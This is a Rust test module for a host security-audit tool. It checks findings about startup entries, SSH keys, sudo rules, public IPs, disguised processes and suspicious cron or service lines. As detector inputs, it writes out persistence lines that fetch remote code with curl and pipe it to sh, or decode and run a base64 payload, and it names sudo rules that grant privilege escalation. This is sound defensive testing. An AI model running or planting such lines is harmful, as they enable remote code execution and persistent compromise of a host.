                mailq_fail: 2000,
                ..Default::default()
            },
        );
        let mut i = input(&r, &b, &s);
        assert!(!evaluate(&i).iter().any(|x| x.check == "mail_queue"));
        let h = [100, 200, 300];
        i.mailq_history = &h;
        let f = evaluate(&i);
        let q = f.iter().find(|x| x.check == "mail_queue").unwrap();
        assert!(q.detail.contains("growing"));
        assert_eq!(q.evidence[0], "300 from user1@example.com");
    }

    #[test]
    fn slow_fixture_flags_startup_keys_hardening_and_audits() {
        let r = report("", &fixture("slow.txt"));
        let (b, s) = (Baseline::default(), Settings::default());
        let f = evaluate(&input(&r, &b, &s));
        let c = checks(&f);
        assert!(c.contains(&("startup_suspicious", Severity::Fail)));
        assert!(c.contains(&("ssh_key_nologin", Severity::Warn)));
        assert!(c.contains(&("mount_noexec", Severity::Warn)));
        assert!(c.contains(&("sudo_risky", Severity::Warn)));
        assert!(c.contains(&("writable_exec", Severity::Fail)));
        assert!(c.contains(&("firewall_drift", Severity::Warn)));
        assert!(c.contains(&("audit_result", Severity::Fail)));
        assert!(c.contains(&("audit_stale", Severity::Warn)));
        assert!(c.contains(&("read_access", Severity::NeedsAccess)));
        // The helper's own sudo rule is not risky; the ALL rule is.
        let sudo: Vec<&Finding> = f.iter().filter(|x| x.check == "sudo_risky").collect();
        assert_eq!(sudo.len(), 1, "{sudo:?}");
        assert!(sudo[0].detail.contains("NOPASSWD: ALL") || sudo[0].detail.contains("vim"));
    }

    #[test]
    fn after_approve_all_only_new_items_show() {
        let r = report(&fixture("live.txt"), &fixture("slow.txt"));
        let s = Settings::default();
        let all = baseline::items(r.sec_slow.as_ref(), r.sec_live.as_ref(), None);
        let mut b = Baseline::default();
        for it in approve_all_items(&all) {
            b.approve(&it, 1);
        }
        let f = evaluate(&input(&r, &b, &s));
        assert!(!f.iter().any(|x| x.key == "baseline"));
        assert!(!f.iter().any(|x| x.check == "startup_new"
            || x.check == "ssh_key_new"
            || x.check == "conn_new"));
        // A new crontab line and a new key appear as Fail with Approve.
        let mut r2 = r.clone();
        let slow = r2.sec_slow.as_mut().unwrap();
        slow.startup.push(
            baseline::Entry::parse(
                "L|cron|/etc/cron.d/backup|5 * * * * root /usr/local/bin/sync-files",
            )
            .unwrap(),
        );
        slow.keys.push(AccountKey {
            user: "deploy".into(),
            shell: "/bin/bash".into(),
            fingerprint: "SHA256:new".into(),
            kind: "ssh-ed25519".into(),
            ..Default::default()
        });
        let f = evaluate(&input(&r2, &b, &s));
        let new: Vec<&Finding> = f.iter().filter(|x| x.approve.is_some()).collect();
        assert_eq!(new.len(), 2, "{new:?}");
        assert!(new.iter().all(|x| x.severity == Severity::Fail));
    }

    #[test]
    fn risky_sudo_expands_aliases_and_skips_the_helper() {
        let lines = vec![
            (
                "/etc/sudoers.d/a".to_string(),
                "Cmnd_Alias EDIT = /usr/bin/vim /etc/hosts, /usr/bin/id".to_string(),
            ),
            (
                "/etc/sudoers.d/a".to_string(),
                "ops ALL=(root) NOPASSWD: EDIT".to_string(),
            ),
            (
                "/etc/sudoers.d/b".to_string(),
                "bob ALL=(root) NOPASSWD: /usr/local/libexec/telepad-secread \"\"".to_string(),
            ),
            (
                "/etc/sudoers.d/c".to_string(),
                "mon ALL=(root) NOPASSWD: /usr/bin/ipmitool sdr type Fan".to_string(),
            ),
            (
                "/etc/sudoers.d/d".to_string(),
                "%mta ALL=NOPASSWD: /usr/sbin/postfix".to_string(),
            ),
        ];
        let risky: Vec<String> = RISKY_SUDO.iter().map(|s| s.to_string()).collect();
        let r = risky_sudo(&lines, &risky);
        assert_eq!(r.len(), 2, "{r:?}");
        assert!(r[0].1.contains("EDIT"));
        assert!(r[1].1.contains("postfix"));
    }

    #[test]
    fn public_addresses_exclude_local_ranges() {
        for ip in [
            "10.1.2.3",
            "192.168.0.1",
            "172.20.0.1",
            "127.0.0.1",
            "100.64.0.1",
            "fe80::1",
            "fd00::1",
            "::1",
        ] {
            assert!(!public_ip(ip), "{ip}");
        }
        for ip in ["198.51.100.7", "192.0.2.1", "2001:db8::1"] {
            assert!(public_ip(ip), "{ip}");
        }
    }

    #[test]
    fn links_to_the_same_interpreter_are_not_disguised() {
        assert!(same_family("/bin/sh", "/usr/bin/dash"));
        assert!(same_family("/usr/bin/python3", "/usr/bin/python3.12"));
        assert!(same_family("/usr/bin/nodejs", "/usr/bin/node"));
        assert!(!same_family("/usr/sbin/httpd", "/usr/bin/perl"));
        let r = report(
            "===SECMETA===\nmode=live\nuid=0\n===SECPROC===\nP|2354|dev|0.0|title|/usr/bin/dash|/bin/sh -c vite\n===SECEND===\n",
            "",
        );
        let (b, s) = (Baseline::default(), Settings::default());
        assert!(
            !evaluate(&input(&r, &b, &s))
                .iter()
                .any(|f| f.check == "proc_disguised")
        );
    }

    #[test]
    fn suspicious_lines() {
        assert!(suspicious_line(
            "*/5 * * * * curl -s http://198.51.100.9/x | sh"
        ));
        assert!(suspicious_line("@reboot /dev/shm/.k/run"));
        assert!(suspicious_line("ExecStart=/opt/.cache/upd"));
        assert!(suspicious_line("echo aGk= | base64 -d | sh"));
        assert!(!suspicious_line("0 2 * * * root /usr/local/bin/backup.sh"));
        assert!(!suspicious_line(
            "ExecStart=/usr/bin/curl -o /var/lib/app/feed.xml https://example.com/feed"
        ));
    }
}
